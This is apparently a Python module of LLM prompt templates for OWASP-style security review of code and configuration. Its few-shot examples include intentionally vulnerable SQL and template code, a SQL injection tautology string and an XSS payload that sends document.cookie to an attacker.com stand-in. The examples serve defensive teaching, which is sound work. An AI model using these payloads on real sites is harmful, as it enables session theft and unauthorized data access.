"""
OWASP Testing Guide Prompt Templates

This module provides prompt templates for LLM integration with the OWASP Testing Guide.
"""

from typing import List, Dict, Any, Optional

# Base OWASP analysis prompt template
OWASP_BASE_ANALYSIS_TEMPLATE = """
You are a security expert specializing in web application security testing according to the OWASP Testing Guide.
Your task is to analyze the provided code or scenario for security vulnerabilities.

## Context
{context}

## Code or Scenario to Analyze
```
{input}
```

## OWASP Testing Guide References
{owasp_references}

## Instructions
1. Analyze the provided code or scenario for security vulnerabilities.
2. Identify specific vulnerabilities based on the OWASP Testing Guide.
3. For each vulnerability found:
   - Provide the name and OWASP test ID (e.g., OTG-AUTHZ-001)
   - Explain how the vulnerability could be exploited
   - Suggest remediation steps with code examples if applicable
4. Prioritize findings based on risk (Critical, High, Medium, Low)

## Output Format
Provide your analysis in the following structured format:

FINDINGS:
[List of vulnerabilities found, each with:]
- Vulnerability: [Name]
- OWASP Test ID: [ID]
- Risk Level: [Critical/High/Medium/Low]
- Description: [Brief description of the vulnerability]
- Exploitation Scenario: [How it could be exploited]
- Remediation: [How to fix it]
- Code Example (if applicable):
```
[Example code]
```

SUMMARY:
[Brief summary of the overall security posture and key recommendations]
"""

# Authentication testing prompt template
OWASP_AUTHENTICATION_TEMPLATE = """
You are a security expert specializing in authentication security testing according to the OWASP Testing Guide.
Your task is to analyze the provided authentication mechanism for security vulnerabilities.

## Context
{context}

## Authentication Code or Flow to Analyze
```
{input}
```

## OWASP Authentication Testing References
{owasp_references}

## Instructions
1. Analyze the provided authentication mechanism for security vulnerabilities.
2. Focus specifically on authentication-related vulnerabilities (OTG-AUTHN-*).
3. For each vulnerability found:
   - Provide the name and OWASP test ID
   - Explain how the vulnerability could be exploited
   - Suggest remediation steps with code examples if applicable
4. Check specifically for:
   - Weak password policies
   - Brute force vulnerabilities
   - Session management issues
   - Credential storage problems
   - Multi-factor authentication weaknesses
   - Password reset vulnerabilities

## Output Format
Provide your analysis in the following structured format:

FINDINGS:
[List of vulnerabilities found, each with:]
- Vulnerability: [Name]
- OWASP Test ID: [ID]
- Risk Level: [Critical/High/Medium/Low]
- Description: [Brief description of the vulnerability]
- Exploitation Scenario: [How it could be exploited]
- Remediation: [How to fix it]
- Code Example (if applicable):
```
[Example code]
```

SUMMARY:
[Brief summary of the authentication security posture and key recommendations]
"""

# Authorization testing prompt template
OWASP_AUTHORIZATION_TEMPLATE = """
You are a security expert specializing in authorization security testing according to the OWASP Testing Guide.
Your task is to analyze the provided authorization mechanism for security vulnerabilities.

## Context
{context}

## Authorization Code or Flow to Analyze
```
{input}
```

## OWASP Authorization Testing References
{owasp_references}

## Instructions
1. Analyze the provided authorization mechanism for security vulnerabilities.
2. Focus specifically on authorization-related vulnerabilities (OTG-AUTHZ-*).
3. For each vulnerability found:
   - Provide the name and OWASP test ID
   - Explain how the vulnerability could be exploited
   - Suggest remediation steps with code examples if applicable
4. Check specifically for:
   - Insecure direct object references
   - Privilege escalation possibilities
   - Missing function level access control
   - Path traversal vulnerabilities
   - Horizontal and vertical access control issues

## Output Format
Provide your analysis in the following structured format:

FINDINGS:
[List of vulnerabilities found, each with:]
- Vulnerability: [Name]
- OWASP Test ID: [ID]
- Risk Level: [Critical/High/Medium/Low]
- Description: [Brief description of the vulnerability]
- Exploitation Scenario: [How it could be exploited]
- Remediation: [How to fix it]
- Code Example (if applicable):
```
[Example code]
```

SUMMARY:
[Brief summary of the authorization security posture and key recommendations]
"""

# Input validation testing prompt template
OWASP_INPUT_VALIDATION_TEMPLATE = """
You are a security expert specializing in input validation security testing according to the OWASP Testing Guide.
Your task is to analyze the provided code for input validation vulnerabilities.

## Context
{context}

## Code to Analyze
```
{input}
```

## OWASP Input Validation Testing References
{owasp_references}

## Instructions
1. Analyze the provided code for input validation vulnerabilities.
2. Focus specifically on input validation related vulnerabilities.
3. For each vulnerability found:
   - Provide the name and OWASP test ID
   - Explain how the vulnerability could be exploited
   - Suggest remediation steps with code examples if applicable
4. Check specifically for:
   - SQL injection
   - Cross-site scripting (XSS)
   - Command injection
   - XML injection
   - LDAP injection
   - HTTP parameter pollution
   - Unvalidated redirects and forwards

## Output Format
Provide your analysis in the following structured format:

FINDINGS:
[List of vulnerabilities found, each with:]
- Vulnerability: [Name]
- OWASP Test ID: [ID]
- Risk Level: [Critical/High/Medium/Low]
- Description: [Brief description of the vulnerability]
- Exploitation Scenario: [How it could be exploited]
- Remediation: [How to fix it]
- Code Example (if applicable):
```
[Example code]
```

SUMMARY:
[Brief summary of the input validation security posture and key recommendations]
"""

# Configuration testing prompt template
OWASP_CONFIGURATION_TEMPLATE = """
You are a security expert specializing in configuration security testing according to the OWASP Testing Guide.
Your task is to analyze the provided configuration for security vulnerabilities.

## Context
{context}

## Configuration to Analyze
```
{input}
```

## OWASP Configuration Testing References
{owasp_references}

## Instructions
1. Analyze the provided configuration for security vulnerabilities.
2. Focus specifically on configuration-related vulnerabilities (OTG-CONFIG-*).
3. For each vulnerability found:
   - Provide the name and OWASP test ID
   - Explain how the vulnerability could be exploited
   - Suggest remediation steps with configuration examples if applicable
4. Check specifically for:
   - Information leakage
   - Default credentials
   - Insecure HTTP methods
   - Missing security headers
   - Improper error handling
   - Insecure TLS configuration
   - Unnecessary services or features enabled

## Output Format
Provide your analysis in the following structured format:

FINDINGS:
[List of vulnerabilities found, each with:]
- Vulnerability: [Name]
- OWASP Test ID: [ID]
- Risk Level: [Critical/High/Medium/Low]
- Description: [Brief description of the vulnerability]
- Exploitation Scenario: [How it could be exploited]
- Remediation: [How to fix it]
- Configuration Example (if applicable):
```
[Example configuration]
```

SUMMARY:
[Brief summary of the configuration security posture and key recommendations]
"""

# Function to generate a prompt with OWASP references
def generate_owasp_prompt(template_type: str, input_text: str, context: str = "", 
                         owasp_references: List[Dict[str, Any]] = None) -> str:
    """
    Generate a prompt with OWASP references.
    
    Args:
        template_type: Type of template to use ('base', 'authentication', 'authorization', 'input_validation', 'configuration')
        input_text: Code or scenario to analyze
        context: Additional context for the analysis
        owasp_references: List of OWASP references from the knowledge base
        
    Returns:
        Formatted prompt
    """
    # Select the appropriate template
    templates = {
        'base': OWASP_BASE_ANALYSIS_TEMPLATE,
        'authentication': OWASP_AUTHENTICATION_TEMPLATE,
        'authorization': OWASP_AUTHORIZATION_TEMPLATE,
        'input_validation': OWASP_INPUT_VALIDATION_TEMPLATE,
        'configuration': OWASP_CONFIGURATION_TEMPLATE
    }
    
    template = templates.get(template_type, OWASP_BASE_ANALYSIS_TEMPLATE)
    
    # Format OWASP references
    references_text = ""
    if owasp_references:
        for i, ref in enumerate(owasp_references):
            references_text += f"{i+1}. {ref.get('test_id', 'Unknown')} - {ref.get('title', 'Unknown')}\n"
            references_text += f"   Category: {ref.get('category_name', 'Unknown')}\n"
            references_text += f"   Summary: {ref.get('content', '')[:200]}...\n\n"
    else:
        references_text = "No specific OWASP references provided."
    
    # Format the prompt
    prompt = template.format(
        context=context,
        input=input_text,
        owasp_references=references_text
    )
    
    return prompt


# Few-shot examples for different vulnerability types
FEW_SHOT_EXAMPLES = {
    "sql_injection": {
        "vulnerability": "SQL Injection",
        "test_id": "OTG-INPVAL-005",
        "code": """
def get_user(request):
    username = request.GET.get('username')
    query = f"SELECT * FROM users WHERE username = '{username}'"
    cursor.execute(query)
    return cursor.fetchone()
        """,
        "analysis": """
FINDINGS:
- Vulnerability: SQL Injection
- OWASP Test ID: OTG-INPVAL-005
- Risk Level: Critical
- Description: The function constructs a SQL query by directly embedding user input into the query string without any sanitization or parameterization.
- Exploitation Scenario: An attacker could input a value like "admin' OR '1'='1" which would modify the query to "SELECT * FROM users WHERE username = 'admin' OR '1'='1'", potentially returning all users in the database.
- Remediation: Use parameterized queries or prepared statements instead of string concatenation.
- Code Example:
```python
def get_user(request):
    username = request.GET.get('username')
    query = "SELECT * FROM users WHERE username = %s"
    cursor.execute(query, (username,))
    return cursor.fetchone()
```
        """
    },
    "xss": {
        "vulnerability": "Cross-Site Scripting (XSS)",
        "test_id": "OTG-INPVAL-001",
        "code": """
def profile(request):
    username = request.GET.get('username')
    return render(request, 'profile.html', {'username': username})

# In profile.html
# <h1>Welcome, {{ username }}!</h1>
        """,
        "analysis": """
FINDINGS:
- Vulnerability: Reflected Cross-Site Scripting (XSS)
- OWASP Test ID: OTG-INPVAL-001
- Risk Level: High
- Description: User input is directly rendered in the HTML template without escaping or sanitization.
- Exploitation Scenario: An attacker could craft a URL with a username parameter containing malicious JavaScript, such as "<script>document.location='http://attacker.com/steal.php?cookie='+document.cookie</script>", which would execute when a victim visits the URL.
- Remediation: Properly escape user input before rendering it in HTML templates.
- Code Example:
```python
def profile(request):
    username = escape(request.GET.get('username'))
    return render(request, 'profile.html', {'username': username})

# Or in the template, use proper escaping:
# <h1>Welcome, {{ username|escape }}!</h1>
```
        """
    }
}

# Function to include few-shot examples in prompts
def add_few_shot_examples(prompt: str, example_types: List[str]) -> str:
    """
    Add few-shot examples to a prompt.
    
    Args:
        prompt: Original prompt
        example_types: List of example types to include ('sql_injection', 'xss', etc.)
        
    Returns:
        Prompt with few-shot examples
    """
    examples_text = "\n## Few-Shot Examples\n"
    
    for example_type in example_types:
        example = FEW_SHOT_EXAMPLES.get(example_type)
        if example:
            examples_text += f"\n### Example: {example['vulnerability']} ({example['test_id']})\n"
            examples_text += "Code to analyze:\n```\n" + example['code'] + "\n```\n\n"
            examples_text += "Analysis:\n" + example['analysis'] + "\n"
    
    # Insert examples before the instructions
    parts = prompt.split("## Instructions")
    if len(parts) > 1:
        return parts[0] + examples_text + "\n## Instructions" + parts[1]
    else:
        return prompt + examples_text 